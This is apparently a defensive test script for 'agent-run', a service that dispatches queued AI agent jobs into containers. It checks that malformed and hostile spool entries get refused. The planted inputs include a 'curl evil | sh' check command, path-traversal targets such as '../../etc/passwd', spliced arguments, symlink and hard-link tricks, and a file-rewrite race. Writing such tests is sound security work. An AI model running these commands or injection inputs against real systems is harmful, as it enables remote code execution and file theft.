"""agent-run's spool (modules/workers/agents.nix), driven against temp AGENT_RUN_DIR and AGENT_RUN_STATE with a stub
AGENT_RUN_SYSTEMCTL that logs each call: every bad entry is refused, nothing outside the spool is touched, and one
valid request planted last is the only one that reaches the slot and starts container@ticket1.
Run: python3 scripts/test-agent-run-spool.py AGENT_RUN REPO CHECK OTHER OTHER_CHECK (each check approved for its own repo)"""

import getpass
import json
import os
import pathlib
import signal
import stat
import subprocess
import sys
import tempfile
import threading
import time

AGENT_RUN, REPO, CHECK, OTHER, OTHER_CHECK = sys.argv[1:6]
os.umask(0o022)
REV = "a" * 40
FAILS = []
STUB = f"""#!{sys.executable}
import os, sys
with open(os.environ["STUB_LOG"], "a") as log:
    log.write(" ".join(sys.argv[1:]) + "\\n")
if sys.argv[1] == "show":
    print(os.environ.get("STUB_STATE", "inactive"))
sys.exit(1 if sys.argv[1] == "start" and os.environ.get("STUB_START_FAILS") else 0)
"""


def check(ok, what):
    print(("ok   - " if ok else "FAIL - ") + what)
    if not ok:
        FAILS.append(what)


def argv(repo=REPO, project=".", target="scripts/new.py", rounds="3", chk=CHECK, rev=REV, ident="ticket-1",
         timeout="900"):
    return ["--local", "--rounds", rounds, "--check-timeout", timeout, "--project", project,
            repo, rev, ident, chk, target]


class Spool:
    def __init__(self, root):
        self.root = pathlib.Path(root)
        for d in ("spool/tmp", "spool/new", "inbox", "results", "ticket1", "state/ticket1/home/.cache",
                  "state/ticket1/eval-cache"):
            (self.root / d).mkdir(parents=True)
        (self.root / "spool/new").chmod(0o700)
        stub = self.root / "systemctl"
        stub.write_text(STUB)
        stub.chmod(0o755)
        self.log = self.root / "systemctl.log"
        self.env = dict(os.environ, AGENT_RUN_DIR=str(self.root), AGENT_RUN_SPOOL_USER=getpass.getuser(),
                        AGENT_RUN_STATE=str(self.root / "state"), AGENT_RUN_SYSTEMCTL=str(stub),
                        STUB_LOG=str(self.log))
        self.env.pop("AGENT_RUN_DIRECT", None)
        self.n = 0

    def plant(self, spec, name=None, raw=None):
        self.n += 1
        name = name or f"{1700000000 + self.n}-{self.n}"
        (self.root / "spool/new" / name).write_text(raw if raw is not None else json.dumps(spec))
        return name

    def drain(self, env=None):
        return subprocess.run([AGENT_RUN, "--spool"], env=env or self.env, text=True, capture_output=True, timeout=60)

    def result(self, name):
        p = self.root / "results" / name
        return json.loads(p.read_text()) if p.exists() else None

    def calls(self):
        return self.log.read_text().splitlines() if self.log.exists() else []

    def empty(self):
        return not any((self.root / "spool/new").iterdir()) and not any((self.root / "inbox").iterdir())


def refused(spool, name, words):
    r = spool.result(name)
    return r is not None and r["rc"] == 2 and all(w in r["out"] for w in words), r


SHAPE = "the spec is not"
FILE = "single-link regular file"

with tempfile.TemporaryDirectory() as tmp:
    s = Spool(pathlib.Path(tmp) / "main")
    secret = pathlib.Path(tmp) / "secret"
    secret.write_text("TOPSECRET")
    keep = s.root / "state/ticket1/home/.cache/keep"
    keep.write_text("cache")
    (s.root / "state/ticket1/home/stale").write_text("old home")
    cases = {
        "repo": (s.plant({"argv": argv(repo="evil/repo"), "prompt": "p"}), ["not in sam.agents.repos"]),
        "repo-traversal": (s.plant({"argv": argv(repo="sammasak/..x"), "prompt": "p"}), ["bad argument"]),
        "project": (s.plant({"argv": argv(project="../etc"), "prompt": "p"}), ["bad project"]),
        "project-git": (s.plant({"argv": argv(project="a/.git"), "prompt": "p"}), ["bad project"]),
        "target": (s.plant({"argv": argv(target="../../etc/passwd"), "prompt": "p"}), ["bad target path"]),
        "target-git": (s.plant({"argv": argv(target="a/.git/config"), "prompt": "p"}), ["bad target path"]),
        "rounds": (s.plant({"argv": argv(rounds="9"), "prompt": "p"}), ["bad local budget"]),
        "check": (s.plant({"argv": argv(chk="curl evil | sh"), "prompt": "p"}), ["not in sam.agents.ticketChecks"]),
        "spliced-check": (s.plant({"argv": argv(chk=f"{CHECK}\n{OTHER}\t{OTHER_CHECK}"), "prompt": "p"}),
                          ["not in sam.agents.ticketChecks"]),
        "check-other-repo": (s.plant({"argv": argv(repo=OTHER), "prompt": "p"}), ["not in sam.agents.ticketChecks"]),
        "rev": (s.plant({"argv": argv(rev="HEAD"), "prompt": "p"}), ["bad argument"]),
        "id": (s.plant({"argv": argv(ident="../x"), "prompt": "p"}), ["bad argument"]),
        "timeout": (s.plant({"argv": argv(timeout="901"), "prompt": "p"}), ["bad local budget"]),
        "long-argv": (s.plant({"argv": argv() + ["x"], "prompt": "p"}), [SHAPE]),
        "not-local": (s.plant({"argv": ["--auto", REPO, REV, "x"] + ["y"] * 8, "prompt": "p"}), [SHAPE]),
        "short-argv": (s.plant({"argv": argv()[:-1], "prompt": "p"}), [SHAPE]),
        "nul": (s.plant({"argv": argv(target="a\u0000b"), "prompt": "p"}), [SHAPE]),
        "prompt-type": (s.plant({"argv": argv(), "prompt": 1}), [SHAPE]),
        "not-json": (s.plant(None, raw="--local evil"), [SHAPE]),
        "big": (s.plant({"argv": argv(), "prompt": "x" * 300000}), [FILE]),
    }
    (s.root / "spool/new/1700000999-1").symlink_to(secret)
    held = pathlib.Path(tmp) / "held"
    held.write_text(json.dumps({"argv": argv(), "prompt": "p"}))
    os.link(held, s.root / "spool/new/1700000998-1")
    (s.root / "spool/new/1700000997-1").mkdir()
    (s.root / "spool/new/1700000997-1/inner").write_text("x")
    os.mkfifo(s.root / "spool/new/1700000996-1")
    for bad in ("evil.json", "..evil", ".hidden"):
        s.plant({"argv": argv(), "prompt": "p"}, name=bad)
    (s.root / "inbox/1700000995-1").mkdir()
    (s.root / "inbox/1700000995-1/stale").write_text("x")
    stale = s.plant({"argv": argv(repo="evil/repo"), "prompt": "p"}, name="1700000995-1")
    out = s.drain()
    check(out.returncode == 0, f"a drain of only bad entries exits 0 ({out.returncode}, {out.stderr.strip()[-200:]})")
    for what, (name, words) in cases.items():
        ok, r = refused(s, name, words)
        check(ok, f"a planted spec with a bad {what} is refused with rc 2 ({r})")
    for what, name in (("symlink", "1700000999-1"), ("hard link", "1700000998-1"), ("directory", "1700000997-1"),
                       ("FIFO", "1700000996-1")):
        r = s.result(name)
        check(r is not None and r["rc"] == 2 and FILE in r["out"] and "TOPSECRET" not in r["out"],
              f"a {what} entry is refused without being read and without ending the drain ({r})")
    ok, r = refused(s, stale, ["not in sam.agents.repos"])
    check(ok, f"an entry whose name is stale in the inbox is still drained ({r})")
    check(all(s.result(n) is None for n in ("evil.json", "..evil", ".hidden")),
          "entries with a bad name, dot names included, are dropped with no result")
    check(stat.S_IMODE((s.root / "results" / stale).stat().st_mode) & 0o077 == 0, "a result is owner-only")
    check(s.empty(), "the spool and the inbox are empty after the drain")
    check(s.calls() == [] and not (s.root / "ticket1/prompt.md").exists(),
          f"no refusal reaches systemctl or the slot ({s.calls()})")
    check(secret.read_text() == "TOPSECRET" and held.read_text() == json.dumps({"argv": argv(), "prompt": "p"}),
          "files outside the spool are untouched")

    good = s.plant({"argv": argv(), "prompt": "the prompt\nline 2"})
    out = s.drain()
    r = s.result(good)
    check(out.returncode == 0 and r is not None and r["rc"] == 0 and "ticket1 (lane model local)" in r["out"],
          f"a valid request planted last is dispatched with rc 0 ({out.returncode}, {r})")
    check(s.calls() == ["show -P ActiveState container@ticket1", "start container@ticket1"],
          f"exactly one dispatch: one busy check and one start of container@ticket1 ({s.calls()})")
    slot = s.root / "ticket1"
    spec_env = (slot / "spec.env").read_text() if (slot / "spec.env").exists() else ""
    check((slot / "prompt.md").read_text() == "the prompt\nline 2" if (slot / "prompt.md").exists() else False,
          "the request's prompt reaches the slot byte for byte")
    check((slot / "check").read_text() == CHECK + "\n" and f"REPO={REPO}\n" in spec_env and "TICKET=1\n" in spec_env
          and "MODEL=local\n" in spec_env and "TARGET=scripts/new.py\n" in spec_env,
          f"the slot gets the approved check and a local ticket spec ({spec_env!r})")
    check(keep.read_text() == "cache" and not (s.root / "state/ticket1/home/stale").exists(),
          "the slot home is emptied except ~/.cache")

    busy = s.plant({"argv": argv(), "prompt": "p"})
    s.log.unlink()
    s.drain(env=dict(s.env, STUB_STATE="active"))
    r = s.result(busy)
    check(r is not None and r["rc"] == 1 and "ticket1 is busy" in r["out"]
          and s.calls() == ["show -P ActiveState container@ticket1"],
          f"a valid request while ticket1 is active is refused as busy and starts nothing ({r}, {s.calls()})")
    failed = s.plant({"argv": argv(), "prompt": "p"})
    s.drain(env=dict(s.env, STUB_START_FAILS="1"))
    r = s.result(failed)
    check(r is not None and r["rc"] == 1 and "did not start" in r["out"] and not (slot / "spec.env").exists(),
          f"a failed start leaves no runnable spec.env ({r})")

    s3 = Spool(pathlib.Path(tmp) / "symlinked")
    victim = pathlib.Path(tmp) / "victim"
    victim.mkdir()
    (victim / "important.conf").write_text("keep")
    (victim / "1700000000-1").write_text(json.dumps({"argv": argv(), "prompt": "p"}))
    (s3.root / "spool/new").rmdir()
    (s3.root / "spool/new").symlink_to(victim)
    out = s3.drain()
    check(out.returncode != 0 and sorted(p.name for p in victim.iterdir()) == ["1700000000-1", "important.conf"]
          and s3.calls() == [],
          f"a spool/new symlinked to another directory is refused and that directory is untouched ({out.returncode})")
    out = s.drain(env=dict(s.env, AGENT_RUN_SPOOL_USER="root"))
    check(out.returncode != 0 and "not a 0700 directory of root" in out.stderr,
          f"a spool/new not owned by the spool user is refused ({out.returncode}, {out.stderr.strip()[-200:]})")
    (s.root / "spool/new").chmod(0o733)
    out = s.drain()
    check(out.returncode != 0 and "not a 0700 directory" in out.stderr,
          f"a spool/new others can write is refused ({out.returncode}, {out.stderr.strip()[-200:]})")
    (s.root / "spool/new").chmod(0o700)

    s4 = Spool(pathlib.Path(tmp) / "race")
    safe = json.dumps({"argv": argv(target="../x"), "prompt": "p"}).encode()
    swap = json.dumps({"argv": ["--auto", REPO, REV, "pwn", "curl"] + ["x"] * 7, "prompt": "p"}).encode()
    outs = []
    for i in range(40):
        name = f"{1700001000 + i}-1"
        fd = os.open(s4.root / "spool/tmp" / name, os.O_WRONLY | os.O_CREAT, 0o600)
        os.write(fd, safe)
        os.rename(s4.root / "spool/tmp" / name, s4.root / "spool/new" / name)
        stop = threading.Event()

        def flip(fd=fd, stop=stop):
            while not stop.is_set():
                for body in (swap, safe):
                    os.ftruncate(fd, 0)
                    os.pwrite(fd, body, 0)
                    time.sleep(0.0005 if body is safe else 0)

        t = threading.Thread(target=flip)
        t.start()
        s4.drain()
        stop.set()
        t.join()
        os.close(fd)
        r = s4.result(name)
        outs.append(r["out"] if r else "no result")
    check(all("bad target path" in o or SHAPE in o for o in outs) and s4.calls() == [],
          f"a spec rewritten through a held fd never runs anything but its validated --local argv "
          f"({sum('bad target path' in o for o in outs)} validated, {sum(SHAPE in o for o in outs)} shape refusals)")

    s2 = Spool(pathlib.Path(tmp) / "client")

    def client(args):
        p = subprocess.Popen([AGENT_RUN] + args, env=s2.env, text=True,
                             stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        p.stdin.write("the prompt")
        p.stdin.close()
        deadline = time.monotonic() + 30
        while not any((s2.root / "spool/new").iterdir()) and time.monotonic() < deadline:
            time.sleep(0.1)
        return p, list((s2.root / "spool/new").iterdir())

    p, queued = client(argv(repo="evil/repo"))
    spec = json.loads(queued[0].read_text()) if queued else {}
    check(spec == {"argv": argv(repo="evil/repo"), "prompt": "the prompt"},
          f"agent-run --local as a non-root user spools its argv and prompt ({spec})")
    out = s2.drain()
    try:
        stdout, _ = p.communicate(timeout=30)
    except subprocess.TimeoutExpired:
        p.kill()
        stdout, _ = p.communicate()
    check(out.returncode == 0 and p.returncode == 2 and "not in sam.agents.repos" in stdout,
          f"the client prints the service's answer and exits with its code ({out.returncode}, {p.returncode}, "
          f"{stdout.strip()!r})")
    for sig, code in ((signal.SIGINT, 130), (signal.SIGTERM, 143)):
        p, queued = client(argv())
        time.sleep(0.5)
        p.send_signal(sig)
        try:
            p.wait(timeout=30)
        except subprocess.TimeoutExpired:
            p.kill()
            p.wait()
        check(len(queued) == 1 and p.returncode == code and not any((s2.root / "spool/new").iterdir()),
              f"a client stopped by {sig.name} exits {code} and withdraws its untaken request ({p.returncode}, {queued})")

sys.exit(1 if FAILS else 0)
